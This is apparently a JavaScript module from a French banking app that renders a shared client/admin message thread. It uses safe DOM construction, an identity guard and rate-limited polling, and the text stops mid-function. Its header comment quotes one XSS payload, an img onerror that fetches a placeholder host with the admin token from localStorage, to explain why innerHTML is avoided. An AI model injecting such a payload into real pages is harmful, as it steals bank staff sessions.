/* =============================================================================
   EKBANKING — MESSAGERIE : MOTEUR DE RENDU PARTAGÉ
   -----------------------------------------------------------------------------
   Le fil de discussion s'affiche à DEUX endroits — l'espace client
   (/app/messages.html) et le back-office (/admin/messages.html) — et il doit
   s'y afficher de la MÊME façon. D'où ce module unique : une seule fonction
   construit les bulles, une seule décide de l'auto-défilement, une seule
   fabrique le sondage. Deux copies auraient divergé, et c'est exactement du
   côté où la copie aurait dérivé — l'écran de l'administrateur — que se joue
   le risque d'injection.

   ═════════════════════════════════════════════════════════════════════════════
   RÈGLE CARDINALE : LE CORPS D'UN MESSAGE EST DU TEXTE, JAMAIS DU BALISAGE
   ═════════════════════════════════════════════════════════════════════════════
   Un message est ÉCRIT PAR UN UTILISATEUR et LU PAR UN ADMINISTRATEUR. Si le
   back-office l'insérait avec innerHTML, un client écrivant

       <img src=x onerror="fetch('//ailleurs/'+localStorage.ek_admin_token)">

   volerait le jeton de session de la banque au moment même où le conseiller
   ouvre la conversation — sans un clic, sans un signe.

   Ce fichier N'ÉCRIT JAMAIS DANS innerHTML. Tout passe par createElement +
   textContent + createTextNode. Deux corollaires qu'il ne faut pas défaire :

   1. AUCUNE MISE EN FORME AUTOMATIQUE. Pas de détection d'URL transformée en
      <a>, pas de *gras*, pas d'émoticônes remplacées par des images. Chacune
      de ces « améliorations » consiste à reconstruire du HTML à partir du
      texte de l'utilisateur — c'est-à-dire à rouvrir la porte que
      textContent vient de fermer.
   2. LES RETOURS À LA LIGNE SONT RENDUS PAR LE CSS, pas par des <br> :
      `white-space: pre-wrap` (messagerie.css §5). Le texte reste un seul nœud
      texte, indivisible et inerte.

   Les icônes SVG posées ici viennent de shared/icons.js — constantes écrites
   dans le code, jamais de donnée d'API : elles sont hors de ce périmètre.

   ═════════════════════════════════════════════════════════════════════════════
   AUTONOMIE
   ═════════════════════════════════════════════════════════════════════════════
   Ce module ne dépend NI de client-app/app.js NI de admin-panel/app.js : ils
   déclarent tous deux `api()`, `formatDate()`, `showMsg()` au même nom mais
   pas au même comportement. Il peut donc être chargé avant ou après eux, dans
   n'importe quel ordre. Les appels réseau restent la responsabilité de la
   page, qui utilise SON api() — donc SON jeton et SA politique de 401.
   ============================================================================= */
(function (window, document) {
  "use strict";

  if (window.EKMessagerie) return;

  /* Plafond de saisie côté écran. Le serveur a le sien, qui fait foi : si le
     nôtre est plus large, l'envoi part et revient en erreur affichée — pas
     de perte de texte. Il n'est ici que pour prévenir AVANT d'envoyer. */
  var MAX_CARACTERES = 4000;

  /* Fenêtre de tolérance pour « le lecteur est en bas du fil ». 60px : la
     hauteur d'une ligne de bulle, assez pour absorber les arrondis de
     scrollHeight sans capturer un lecteur réellement remonté. */
  var COLLE_PX = 60;

  /* ==========================================================================
     1. NORMALISATION — une seule forme de message pour les deux écrans
     ========================================================================== */

  /* ⚠️ `corps` en premier : c'est le nom servi par backend/src/routes/messages.ts
     (vueMessage). Les autres écritures sont un filet pour un remaniement, pas
     une hésitation sur le contrat. */
  function texteDe(m) {
    var candidats = [m.corps, m.body, m.texte, m.content, m.message, m.text];
    for (var i = 0; i < candidats.length; i++) {
      if (typeof candidats[i] === "string") return candidats[i];
    }
    return "";
  }

  function dateDe(m) {
    return m.envoyeAt || m.createdAt || m.created_at || m.date || m.envoyeLe || m.sentAt || null;
  }

  /**
   * NUMÉRO D'ORDRE DANS LE FIL (1, 2, 3…), attribué par le serveur.
   *
   * C'est LE curseur du sondage, et ce n'est ni l'identifiant ni la date :
   * un uuid v4 n'est pas ordonné, et deux messages écrits dans la même
   * milliseconde seraient départagés au hasard par `createdAt` — le sondage en
   * sauterait un, qui n'apparaîtrait jamais à l'écran. Voir l'en-tête du modèle
   * Message dans backend/prisma/schema.prisma, qui pose la même règle.
   */
  function seqDe(m) {
    var v = m.seq;
    if (v === undefined || v === null || v === "") return null;
    var n = Number(v);
    return isFinite(n) ? n : null;
  }

  /**
   * De quel CÔTÉ vient ce message : "CLIENT" (le titulaire) ou "ADMIN" (la
   * banque) ? Le serveur peut l'exprimer de plusieurs façons ; on les accepte
   * toutes plutôt que de parier sur une seule. En dernier recours, la présence
   * d'un identifiant d'administrateur tranche.
   *
   * Cette tolérance est un FILET, pas un plan : la forme réelle est celle des
   * routes de backend/src/routes/, et c'est elle qui doit guider les évolutions.
   */
  function coteDe(m) {
    if (typeof m.fromClient === "boolean") return m.fromClient ? "CLIENT" : "ADMIN";
    if (typeof m.deLaBanque === "boolean") return m.deLaBanque ? "ADMIN" : "CLIENT";
    if (typeof m.isAdmin === "boolean") return m.isAdmin ? "ADMIN" : "CLIENT";

    var brut = m.sender || m.auteur || m.expediteur || m.from || m.direction || m.role || m.senderType;
    var v = String(brut === undefined || brut === null ? "" : brut).toUpperCase();
    if (v) {
      if (v.indexOf("ADMIN") >= 0 || v.indexOf("BANQUE") >= 0 || v.indexOf("BANK") >= 0 ||
          v.indexOf("CONSEILL") >= 0 || v.indexOf("AGENT") >= 0 || v === "OUT" || v === "SORTANT") {
        return "ADMIN";
      }
      if (v.indexOf("CLIENT") >= 0 || v.indexOf("USER") >= 0 || v.indexOf("TITULAIRE") >= 0 ||
          v === "IN" || v === "ENTRANT") {
        return "CLIENT";
      }
    }

    if (m.adminId || m.adminUserId) return "ADMIN";
    return "CLIENT";
  }

  /* Nom d'auteur éventuellement fourni par le serveur. Purement décoratif :
     il est posé en textContent comme le reste. */
  function auteurDe(m) {
    var n = m.authorName || m.auteurNom || m.senderName || m.adminName;
    return typeof n === "string" && n.trim() ? n.trim() : null;
  }

  /**
   * Clé de dédoublonnage. Un identifiant quand il existe ; sinon une empreinte
   * (côté + date + texte) — sans quoi un sondage qui renverrait deux fois la
   * même fenêtre empilerait les doublons dans le fil.
   */
  function cleDe(m) {
    if (m.id !== undefined && m.id !== null && m.id !== "") return "id:" + String(m.id);
    return "x:" + m.cote + "|" + String(m.date || "") + "|" + m.texte.slice(0, 120);
  }

  function normaliser(brut, monCote) {
    if (!brut || typeof brut !== "object") return null;
    var cote = coteDe(brut);
    var m = {
      id: brut.id === undefined || brut.id === null ? null : String(brut.id),
      seq: seqDe(brut),
      texte: texteDe(brut),
      cote: cote,
      camp: cote === monCote ? "moi" : "eux",
      auteur: auteurDe(brut),
      date: dateDe(brut),
      lu: brut.luAt || brut.readAt || brut.luLe || null,
    };
    m.cle = cleDe(m);
    return m;
  }

  /**
   * Extrait le tableau de messages d'une charge utile, qu'elle soit le tableau
   * lui-même ou un objet qui l'enveloppe. Ne devine rien d'autre : si aucune
   * de ces formes ne correspond, on renvoie un tableau vide — un fil vide vaut
   * mieux qu'une exception dans une page de banque.
   */
  function extraireListe(charge) {
    if (Array.isArray(charge)) return charge;
    if (!charge || typeof charge !== "object") return [];
    var cles = ["messages", "conversations", "items", "data", "resultats", "results"];
    for (var i = 0; i < cles.length; i++) {
      if (Array.isArray(charge[cles[i]])) return charge[cles[i]];
    }
    return [];
  }

  /* ==========================================================================
     2. DATES
     ========================================================================== */

  function d(iso) {
    var v = new Date(iso);
    return isNaN(v.getTime()) ? null : v;
  }

  function heure(iso) {
    var v = d(iso);
    if (!v) return "";
    return v.toLocaleTimeString("fr-FR", { hour: "2-digit", minute: "2-digit" });
  }

  function horodatageComplet(iso) {
    var v = d(iso);
    if (!v) return "";
    return v.toLocaleString("fr-FR", { dateStyle: "full", timeStyle: "short" });
  }

  function cleJour(iso) {
    var v = d(iso);
    if (!v) return "";
    /* Composée à la main plutôt que par toISOString() : celui-ci bascule en
       UTC et ferait changer de journée tous les messages du soir. */
    return v.getFullYear() + "-" + (v.getMonth() + 1) + "-" + v.getDate();
  }

  /** « Aujourd'hui », « Hier », sinon la date en toutes lettres. */
  function libelleJour(iso) {
    var v = d(iso);
    if (!v) return "";
    var aujourdhui = new Date();
    var hier = new Date();
    hier.setDate(hier.getDate() - 1);
    if (cleJour(iso) === cleJour(aujourdhui)) return "Aujourd'hui";
    if (cleJour(iso) === cleJour(hier)) return "Hier";
    return v.toLocaleDateString("fr-FR", { weekday: "long", day: "numeric", month: "long", year: "numeric" });
  }

  /** Date courte pour la liste des conversations : « 14:32 » ou « 12/07 ». */
  function dateCourte(iso) {
    var v = d(iso);
    if (!v) return "";
    if (cleJour(iso) === cleJour(new Date())) return heure(iso);
    return v.toLocaleDateString("fr-FR", { day: "2-digit", month: "2-digit" });
  }

  /* ==========================================================================
     3. PETITS OUTILS DOM
     ========================================================================== */

  function el(tag, classe, texte) {
    var node = document.createElement(tag);
    if (classe) node.className = classe;
    if (texte !== undefined && texte !== null) node.textContent = String(texte);
    return node;
  }

  function vider(node) {
    while (node && node.firstChild) node.removeChild(node.firstChild);
  }

  /** Deux initiales pour l'avatar de la liste des conversations. */
  function initiales(nom) {
    var mots = String(nom || "").trim().split(/\s+/).filter(Boolean);
    if (!mots.length) return "?";
    if (mots.length === 1) return mots[0].slice(0, 2).toUpperCase();
    return (mots[0][0] + mots[mots.length - 1][0]).toUpperCase();
  }

  /** Icône de shared/icons.js, ou rien si le module n'est pas chargé. */
  function icone(nom, taille) {
    if (!window.EKIcons || !window.EKIcons.has || !window.EKIcons.has(nom)) return null;
    try { return window.EKIcons.node(nom, { size: taille || 18 }); } catch (e) { return null; }
  }

  /**
   * Le champ de saisie grandit avec le texte, puis défile. `max-height` est
   * posé par le CSS : on ne fait qu'aligner la hauteur sur le contenu.
   */
  function autoTaille(textarea) {
    if (!textarea) return;
    var ajuster = function () {
      textarea.style.height = "auto";
      textarea.style.height = Math.min(textarea.scrollHeight, 190) + "px";
    };
    textarea.addEventListener("input", ajuster);
    ajuster();
    return ajuster;
  }

  /* ==========================================================================
     4. LE FIL
     ========================================================================== */

  /**
   * Construit et pilote un fil de discussion.
   *
   * @param {HTMLElement} boite    conteneur .ek-fil-boite (position: relative)
   * @param {Object} options
   *        monCote    "CLIENT" ou "ADMIN" — de quel côté est CET écran
   *        libelleMoi étiquette des bulles envoyées (« Vous »)
   *        libelleEux étiquette des bulles reçues (« Votre conseiller »)
   *        autonome   true : le fil porte sa propre hauteur (espace client)
   */
  function creerFil(boite, options) {
    var opt = options || {};
    var monCote = opt.monCote === "ADMIN" ? "ADMIN" : "CLIENT";
    var libelleMoi = opt.libelleMoi || "Vous";
    var libelleEux = opt.libelleEux || "Votre conseiller";

    var fil = el("div", "ek-fil" + (opt.autonome ? " ek-fil--autonome" : ""));
    /* role="log" + aria-live : un lecteur d'écran annonce les messages qui
       ARRIVENT sans que le lecteur perde sa place. On ne l'arme qu'après le
       premier rendu, sinon les cinquante messages d'historique seraient lus
       d'affilée à l'ouverture de la page. */
    fil.setAttribute("role", "log");
    fil.setAttribute("aria-live", "off");
    fil.setAttribute("aria-relevant", "additions");
    fil.setAttribute("aria-label", opt.libelleFil || "Conversation");
    /* Un conteneur qui défile doit être atteignable au clavier (WCAG 2.1.1). */
    fil.setAttribute("tabindex", "0");

    var pile = el("div", "ek-fil-pile");
    fil.appendChild(pile);

    var neuf = el("button", "ek-fil-neuf", "Nouveaux messages ↓");
    neuf.type = "button";
    neuf.hidden = true;

    vider(boite);
    boite.className = "ek-fil-boite";
    boite.appendChild(fil);
    boite.appendChild(neuf);

    var vues = Object.create(null);   // clé → true
    var ordre = [];                   // messages normalisés, dans l'ordre
    var dernierJour = null;
    var arme = false;                 // aria-live armé ?
    /* Un texte d'attente, un état vide ou un message d'erreur occupe la pile.
       Il doit disparaître dès qu'un vrai message arrive — sinon « Chargement
       de votre conversation… » reste écrit au-dessus des bulles. */
    var placeholder = false;

    function estEnBas() {
      return fil.scrollHeight - fil.scrollTop - fil.clientHeight <= COLLE_PX;
    }

    function defilerEnBas(doux) {
      /* `scrollTop = scrollHeight` plutôt que scrollIntoView : celui-ci fait
         aussi défiler la PAGE, et sur téléphone la barre de navigation
         disparaîtrait à chaque message reçu. */
      if (doux && typeof fil.scrollTo === "function") {
        try { fil.scrollTo({ top: fil.scrollHeight, behavior: "smooth" }); return; } catch (e) { /* repli */ }
      }
      fil.scrollTop = fil.scrollHeight;
    }

    function masquerNeuf() { neuf.hidden = true; }
    neuf.addEventListener("click", function () { masquerNeuf(); defilerEnBas(true); });
    fil.addEventListener("scroll", function () { if (estEnBas()) masquerNeuf(); });

    /* ---------------------------------------------------------------------
       Construction d'UNE bulle. Tout est textContent : le corps du message
       ne peut pas devenir du balisage. Voir l'en-tête du fichier.
       --------------------------------------------------------------------- */
    function bulle(m) {
      var node = el("div", "ek-bulle ek-bulle--" + m.camp);
      if (m.enCours) node.classList.add("ek-bulle--envoi");

      var qui = m.auteur || (m.camp === "moi" ? libelleMoi : libelleEux);
      var auteurNode = el("span", "ek-bulle-auteur", qui);
      /* Étiquette DÉDUITE (le serveur n'a pas nommé l'auteur : c'est le cas de
         tous les messages du titulaire). Elle est marquée pour que
         renommerEux() puisse la corriger quand le nom du client arrive — sans
         jamais toucher aux noms de conseillers, eux, réellement fournis. */
      if (!m.auteur) auteurNode.setAttribute("data-auteur-deduit", "1");
      node.appendChild(auteurNode);

      /* LE point sensible du projet : createElement + textContent.
         `white-space: pre-wrap` (messagerie.css) rend les retours à la ligne
         sans qu'un seul <br> soit fabriqué. */
      node.appendChild(el("p", "ek-bulle-texte", m.texte));

      var heureNode = el("span", "ek-bulle-heure", m.enCours ? "Envoi…" : heure(m.date));
      if (m.date) heureNode.title = horodatageComplet(m.date);
      node.appendChild(heureNode);

      /* Le lecteur d'écran doit savoir QUI parle et QUAND, sans lire une
         étiquette en capitales ni une heure hors contexte. */
      node.setAttribute("aria-label", qui + ", " + (m.date ? horodatageComplet(m.date) : "en cours d'envoi"));
      return node;
    }

    function separateurJour(iso) {
      var s = el("div", "ek-jour", libelleJour(iso));
      s.setAttribute("role", "separator");
      return s;
    }

    /** Retire l'attente / l'état vide / l'erreur avant la première bulle. */
    function nettoyerPlaceholder() {
      if (!placeholder) return;
      vider(pile);
      dernierJour = null;
      placeholder = false;
    }

    function poser(m) {
      var jour = cleJour(m.date);
      if (jour && jour !== dernierJour) {
        pile.appendChild(separateurJour(m.date));
        dernierJour = jour;
      }
      var node = bulle(m);
      pile.appendChild(node);
      return node;
    }

    /* Ordre du fil : le NUMÉRO D'ORDRE d'abord, la date seulement à défaut.
       Deux messages écrits dans la même milliseconde ne sont départagés que
       par l'entier — voir seqDe() plus haut. */
    function comparer(a, b) {
      if (a.seq !== null && b.seq !== null) return a.seq - b.seq;
      var ta = a.date ? new Date(a.date).getTime() : 0;
      var tb = b.date ? new Date(b.date).getTime() : 0;
      return ta - tb;
    }

    /**
     * Redessine la pile entière depuis `ordre`.
     *
     * Nécessaire quand des messages s'insèrent AVANT ceux déjà affichés
     * (« charger les plus anciens ») : les séparateurs de journée doivent être
     * recalculés, et un simple insertBefore en laisserait de faux au milieu.
     *
     * `aria-live` est coupé le temps du redessin : sans cela, recharger
     * l'historique ferait relire à voix haute toute la conversation.
     */
    function rendreTout(ancrerEnHaut) {
      var hauteurAvant = fil.scrollHeight;
      var topAvant = fil.scrollTop;
      var etat = fil.getAttribute("aria-live");
      fil.setAttribute("aria-live", "off");

      vider(pile);
      dernierJour = null;
      placeholder = false;
      for (var i = 0; i < ordre.length; i++) poser(ordre[i]);

      if (ancrerEnHaut) {
        /* Le contenu a grandi PAR LE HAUT : on décale d'autant pour que le
           message que le lecteur regardait reste exactement sous ses yeux. */
        fil.scrollTop = topAvant + (fil.scrollHeight - hauteurAvant);
      }

      if (arme) {
        window.setTimeout(function () { fil.setAttribute("aria-live", etat || "polite"); }, 200);
      }
    }

    /* ---------------------------------------------------------------------
       API publique du fil
       --------------------------------------------------------------------- */

    return {
      element: fil,

      /** Vide entièrement le fil (changement de conversation côté admin). */
      reinitialiser: function () {
        vider(pile);
        vues = Object.create(null);
        ordre = [];
        dernierJour = null;
        arme = false;
        placeholder = false;
        fil.setAttribute("aria-live", "off");
        masquerNeuf();
      },

      /**
       * Ajoute des messages. Les doublons sont ignorés — le sondage peut donc
       * renvoyer une fenêtre qui chevauche sans rien empiler deux fois.
       * @returns {number} nombre de messages réellement ajoutés
       */
      ajouter: function (bruts) {
        var liste = extraireListe(bruts);
        if (!liste.length) return 0;

        var colle = estEnBas();
        var ajoutes = 0;
        var deMoi = false;
        var premiereFournee = ordre.length === 0;

        /* Tri défensif : le fil est chronologique même si le serveur
           renvoyait un ordre décroissant (c'est le cas des notifications). */
        var normalises = [];
        for (var i = 0; i < liste.length; i++) {
          var m = normaliser(liste[i], monCote);
          if (!m) continue;
          if (vues[m.cle]) continue;
          normalises.push(m);
        }
        normalises.sort(comparer);
        if (!normalises.length) return 0;

        /* Un message qui se place AVANT le dernier affiché (rattrapage après
           une coupure réseau, réponse d'un autre onglet…) ne peut pas être
           simplement empilé : il fausserait l'ordre ET les séparateurs de
           journée. Ce cas rare passe par un redessin complet, le cas courant
           — la suite du fil — reste un simple ajout. */
        var dernierAffiche = ordre.length ? ordre[ordre.length - 1] : null;
        var desordre = dernierAffiche && comparer(normalises[0], dernierAffiche) < 0;

        for (var j = 0; j < normalises.length; j++) {
          var msg = normalises[j];
          if (vues[msg.cle]) continue;
          if (!desordre) nettoyerPlaceholder();
          vues[msg.cle] = true;
          ordre.push(msg);
          if (!desordre) poser(msg);
          ajoutes += 1;
          if (msg.camp === "moi") deMoi = true;
        }

        if (!ajoutes) return 0;

        if (desordre) {
          ordre.sort(comparer);
          rendreTout(false);
        }

        /* Auto-défilement : on descend si le lecteur était DÉJÀ en bas, ou
           s'il vient lui-même d'écrire. S'il était remonté dans l'historique,
           on ne lui arrache pas sa place — on lui propose de descendre. */
        if (premiereFournee || colle || deMoi) {
          defilerEnBas(!premiereFournee);
          masquerNeuf();
        } else {
          neuf.hidden = false;
        }

        /* On arme l'annonce APRÈS le premier rendu : l'historique n'est pas lu
           d'un bloc, les messages suivants le sont. */
        if (!arme) {
          arme = true;
          window.setTimeout(function () { fil.setAttribute("aria-live", "polite"); }, 400);
        }
        return ajoutes;
      },

      /**
       * Bulle provisoire, affichée pendant l'envoi. Renvoie une fonction qui
       * la retire — le message réel prendra sa place quand le serveur répond.
       * Sans elle, le client tape, clique, et son texte disparaît sans trace
       * pendant la seconde que dure l'aller-retour.
       */
      enAttente: function (texte) {
        nettoyerPlaceholder();
        var provisoire = { texte: texte, camp: "moi", date: new Date().toISOString(), enCours: true };
        var jour = cleJour(provisoire.date);
        if (jour && jour !== dernierJour) {
          pile.appendChild(separateurJour(provisoire.date));
          dernierJour = jour;
        }
        var node = bulle(provisoire);
        pile.appendChild(node);
        defilerEnBas(true);
        masquerNeuf();
        return function () {
          if (node.parentNode) node.parentNode.removeChild(node);
        };
      },

      /** Message d'accueil quand la conversation n'a encore rien. */
      montrerVide: function (titre, texte, nomIcone) {
        vider(pile);
        vues = Object.create(null);
        ordre = [];
        dernierJour = null;
        placeholder = true;
        masquerNeuf();

        var bloc = el("div", "ek-fil-vide");
        var rond = el("span", "ek-fil-vide-icone");
        var svg = icone(nomIcone || "mail", 26);
        if (svg) rond.appendChild(svg);
        bloc.appendChild(rond);
        bloc.appendChild(el("h3", null, titre));
        /* data-aide="non" : ce texte n'est pas une explication à replier, il
           EST l'écran. Replié derrière un « ? », l'état vide serait muet. */
        var p = el("p", null, texte);
        p.setAttribute("data-aide", "non");
        bloc.appendChild(p);
        pile.appendChild(bloc);
      },

      /** Ligne d'attente pendant le premier chargement. */
      montrerChargement: function (texte) {
        vider(pile);
        placeholder = true;
        var p = el("p", "empty", texte || "Chargement de la conversation…");
        p.setAttribute("data-aide", "non");
        pile.appendChild(p);
      },

      /** Échec de chargement : un vrai message, pas un écran blanc. */
      montrerErreur: function (texte) {
        vider(pile);
        vues = Object.create(null);
        ordre = [];
        dernierJour = null;
        placeholder = true;
        var bloc = el("div", "msg error", texte || "Conversation indisponible.");
        bloc.setAttribute("role", "alert");
        pile.appendChild(bloc);
      },

      /**
       * Insère des messages PLUS ANCIENS que ceux déjà affichés
       * (bouton « charger les plus anciens », curseur ?avant=<seq>).
       * La place de lecture est conservée : le message que le lecteur avait
       * sous les yeux reste au même endroit de l'écran.
       * @returns {number} nombre de messages réellement insérés
       */
      ajouterAvant: function (bruts) {
        var liste = extraireListe(bruts);
        if (!liste.length) return 0;

        var inseres = 0;
        for (var i = 0; i < liste.length; i++) {
          var m = normaliser(liste[i], monCote);
          if (!m || vues[m.cle]) continue;
          vues[m.cle] = true;
          ordre.push(m);
          inseres += 1;
        }
        if (!inseres) return 0;

        ordre.sort(comparer);
        rendreTout(true);
        return inseres;
      },

      /**
       * Donne son vrai nom à l'interlocuteur.
       *
       * Le back-office ouvre parfois un fil AVANT de connaître le nom du
       * titulaire (lien profond ?client=<uuid> venu d'une fiche) : les
       * premières bulles portent alors l'étiquette générique « Client ». Cette
       * fonction la remplace dès que le serveur a répondu, sur les bulles déjà
       * posées comme sur les suivantes.
       *
       * Seules les étiquettes DÉDUITES sont touchées : un message signé d'un
       * conseiller garde le nom que le serveur a figé à l'envoi.
       */
      renommerEux: function (nom) {
        var propre = typeof nom === "string" ? nom.trim() : "";
        if (!propre || propre === libelleEux) return;
        libelleEux = propre;
        fil.setAttribute("aria-label", "Conversation avec " + propre);

        var bulles = pile.querySelectorAll(".ek-bulle--eux");
        for (var i = 0; i < bulles.length; i++) {
          var etiquette = bulles[i].querySelector('.ek-bulle-auteur[data-auteur-deduit="1"]');
          if (!etiquette) continue;
          etiquette.textContent = propre;
          var h = bulles[i].querySelector(".ek-bulle-heure");
          bulles[i].setAttribute("aria-label", propre + (h && h.title ? ", " + h.title : ""));
        }
      },

      /** Nombre de messages actuellement affichés. */
      taille: function () { return ordre.length; },

      /**
       * Curseur du sondage incrémental : le PLUS GRAND numéro d'ordre affiché,
       * à passer en `?apres=`. C'est lui qui rend la requête de rafraîchissement
       * quasi vide — le serveur tape l'index (conversationId, seq) et ne rend
       * que ce qui a changé, c'est-à-dire le plus souvent rien.
       *
       * On prend le MAXIMUM et non le dernier de la liste : un redessin ou un
       * message arrivé dans le désordre ne doit jamais faire reculer le
       * curseur, ce qui rejouerait des messages déjà affichés à chaque tour.
       *
       * @returns {number|null} entier, ou null si le fil est vide
       */
      curseur: function () {
        var max = null;
        for (var i = 0; i < ordre.length; i++) {
          var s = ordre[i].seq;
          if (s === null || s === undefined) continue;
          if (max === null || s > max) max = s;
        }
        return max;
      },

      /** Plus PETIT numéro d'ordre affiché, à passer en `?avant=`. */
      curseurAmont: function () {
        var min = null;
        for (var i = 0; i < ordre.length; i++) {
          var s = ordre[i].seq;
          if (s === null || s === undefined) continue;
          if (min === null || s < min) min = s;
        }
        return min;
      },

      defilerEnBas: defilerEnBas,
    };
  }

  /* ==========================================================================
     5. GARDE D'IDENTITÉ — À QUI APPARTIENT LE FIL DÉJÀ AFFICHÉ ?
     --------------------------------------------------------------------------
     Le serveur ne sert QUE le fil du porteur du jeton : il ne mélange rien.
     L'écran, lui, le peut — et c'est ce qui a été mesuré.

     Le jeton vit dans localStorage, qui est PARTAGÉ par tous les onglets de
     l'origine. Qu'une deuxième personne se connecte dans un autre onglet, et le
     jeton est remplacé SOUS la page déjà ouverte. Le sondage suivant part alors
     avec la nouvelle identité, reçoit le fil du nouveau titulaire — parfaitement
     cloisonné côté serveur — et le VERSE dans le fil de l'ancien, déjà rendu.
     Les deux correspondances se retrouvent mêlées sous un seul en-tête.

     Le garde-fou de client-app/app.js ne peut rien ici : il efface la session
     sur un 401, or le jeton substitué est parfaitement VALIDE — simplement
     celui de quelqu'un d'autre. Il n'y a pas d'erreur à intercepter.

     D'où cette garde. Elle fige l'identité au chargement et la revérifie
       · AVANT chaque tour de sondage (c'est ce qui rattrape une substitution
         faite dans le MÊME onglet, que l'événement `storage` n'annonce pas) ;
       · AVANT toute insertion de messages dans le fil (le point de non-retour :
         une fois la bulle posée, elle est lue) ;
       · IMMÉDIATEMENT sur l'événement `storage`, qui signale l'écriture faite
         par un AUTRE onglet — même signal que shared/session-lien.js.

     L'identité est le `sub` du jeton, pas le profil mémorisé : c'est ce que le
     serveur lit pour choisir le fil, et il NE CHANGE PAS quand le client change
     son mot de passe (seul `tv` bouge). Comparer les jetons entiers ferait
     recharger la page à chaque renouvellement légitime.
     ========================================================================== */

  /** Charge utile d'un JWT. AUCUNE vérification : le serveur reste seul juge.
   *  On ne lit ici qu'un identifiant, et seulement pour le COMPARER à lui-même. */
  function chargeJeton(jeton) {
    if (typeof jeton !== "string") return null;
    var morceaux = jeton.split(".");
    if (morceaux.length < 2) return null;
    try {
      var b64 = morceaux[1].replace(/-/g, "+").replace(/_/g, "/");
      while (b64.length % 4) b64 += "=";
      return JSON.parse(window.atob(b64));
    } catch (e) {
      return null;
    }
  }

  /** Identité du porteur actuellement en stock, ou null si la session est partie. */
  function identiteStockee(cleJeton, cleProfil) {
    var jeton = null;
    try { jeton = window.localStorage.getItem(cleJeton); } catch (e) { return null; }
    /* Un navigateur ayant subi l'ancien bug porte la chaîne "undefined" :
       même traitement que getToken() de client-app/app.js. */
    if (!jeton || jeton === "undefined" || jeton === "null") return null;

    var charge = chargeJeton(jeton);
    if (charge && charge.sub) return String(charge.sub);

    /* Repli : jeton illisible (forme inattendue). Le profil mémorisé est écrit
       par le même setSession() que le jeton, il change donc en même temps. */
    if (cleProfil) {
      try {
        var profil = JSON.parse(window.localStorage.getItem(cleProfil) || "null");
        if (profil && profil.id) return String(profil.id);
      } catch (e) { /* profil illisible : on retombe sur le jeton brut */ }
    }
    return "jeton:" + jeton;
  }

  /**
   * Fige l'identité courante et signale toute substitution.
   *
   * @param {Object} options
   *        cleJeton    clé localStorage du jeton (ek_client_token / ek_admin_token)
   *        cleProfil   clé du profil mémorisé, pour le repli (facultatif)
   *        lire        remplace entièrement la lecture ci-dessus (facultatif)
   *        surRupture  action quand l'identité a changé. Par défaut : recharger
   *                    la page — le fil se reconstruit alors PROPREMENT sous la
   *                    nouvelle session, ce que la mesure a confirmé.
   */
  function creerGardeIdentite(options) {
    var opt = options || {};
    var cleJeton = opt.cleJeton || null;
    var cleProfil = opt.cleProfil || null;
    var lire = typeof opt.lire === "function"
      ? opt.lire
      : function () { return identiteStockee(cleJeton, cleProfil); };

    var reference = lire();
    var rompue = false;
    var surRupture = typeof opt.surRupture === "function"
      ? opt.surRupture
      : function () { window.location.reload(); };

    function rompre() {
      if (rompue) return;
      rompue = true;
      /* Une seule fois : sans ce verrou, le sondage ET l'écouteur `storage`
         déclencheraient deux rechargements concurrents. */
      try { surRupture(); } catch (e) { /* rien à sauver : la page s'en va */ }
    }

    /** true tant que le fil affiché appartient bien au porteur du jeton. */
    function intacte() {
      if (rompue) return false;
      if (lire() === reference) return true;
      rompre();
      return false;
    }

    /* Écriture faite par un AUTRE onglet. Ne se déclenche jamais dans l'onglet
       qui écrit : la vérification au tour de sondage reste indispensable. */
    if (cleJeton) {
      window.addEventListener("storage", function (ev) {
        if (ev.key && ev.key !== cleJeton && ev.key !== cleProfil) return;
        intacte();
      });
    }

    return {
      intacte: intacte,
      /** Identité figée, pour un journal ou un test. */
      reference: function () { return reference; },
      /** Réaligne la garde après un changement de session VOULU par la page. */
      resynchroniser: function () { reference = lire(); rompue = false; },
    };
  }

  /* ==========================================================================
     6. SONDAGE — le budget de requêtes est une contrainte, pas un détail
     --------------------------------------------------------------------------
     backend/src/server.ts (hook onRoute) impose 300 requêtes/minute PAR IP sur
     tout /api/. Ce plafond est ÉCRASÉ à l'enregistrement : une route de
     messagerie ne peut pas s'en donner un autre. Un sondage à 2 s, c'est
     30 req/min par onglet — dix onglets ouverts et le client ne peut plus
     consulter son solde (429) parce qu'il a laissé sa messagerie ouverte.

     Ce qu'on fait donc, et qui tient dans le budget :
       · onglet VISIBLE et conversation active  → 10 s, soit 6 req/min ;
       · onglet EN ARRIÈRE-PLAN                 → sondage ARRÊTÉ, 0 req/min,
         avec un rattrapage immédiat au retour (visibilitychange) ;
       · plus d'échange depuis 5 min            → 30 s, soit 2 req/min ;
       · 429 reçu                               → traité comme « rien de neuf »,
         jamais comme une erreur, et on ralentit au lieu d'insister.

     Un client réellement en train de discuter coûte 6 req/min : 2 % du budget.
     Trois onglets : 6 %. Dix onglets : 20 %, il reste 240 req/min pour le
     reste de l'espace client.
     ========================================================================== */

  function creerSondage(options) {
    var opt = options || {};
    var rapide = opt.intervalle || 10000;
    var lent = opt.intervalleLent || 30000;
    var seuilInactivite = opt.seuilInactivite || 5 * 60 * 1000;
    var tache = opt.tache;                 // function(): Promise
    if (typeof tache !== "function") throw new Error("creerSondage: tache manquante");
    /* Garde d'identité (§5). Facultative pour un sondage qui n'affiche aucune
       donnée nominative ; OBLIGATOIRE dès qu'un fil est rendu à l'écran. */
    var garde = opt.garde && typeof opt.garde.intacte === "function" ? opt.garde : null;

    var minuteur = null;
    var enCours = false;
    var actif = false;
    var dernierEchange = Date.now();
    var penalite = 0;                       // ms ajoutés après un échec / un 429

    function delai() {
      var base = Date.now() - dernierEchange > seuilInactivite ? lent : rapide;
      return base + penalite;
    }

    function planifier() {
      if (!actif) return;
      if (minuteur) window.clearTimeout(minuteur);
      /* Onglet caché : on ne planifie RIEN. Le rattrapage se fait au retour. */
      if (document.hidden) return;
      minuteur = window.setTimeout(executer, delai());
    }

    function executer() {
      if (!actif || enCours || document.hidden) { planifier(); return; }
      /* LA SESSION A-T-ELLE CHANGÉ SOUS LA PAGE ? Vérifié AVANT de partir : un
         tour lancé sous une autre identité ramènerait le fil d'un autre
         titulaire dans celui qui est déjà affiché. On s'arrête net — intacte()
         a déjà déclenché le rechargement. */
      if (garde && !garde.intacte()) {
        actif = false;
        if (minuteur) { window.clearTimeout(minuteur); minuteur = null; }
        return;
      }
      enCours = true;
      var fin = function () { enCours = false; planifier(); };
      var p;
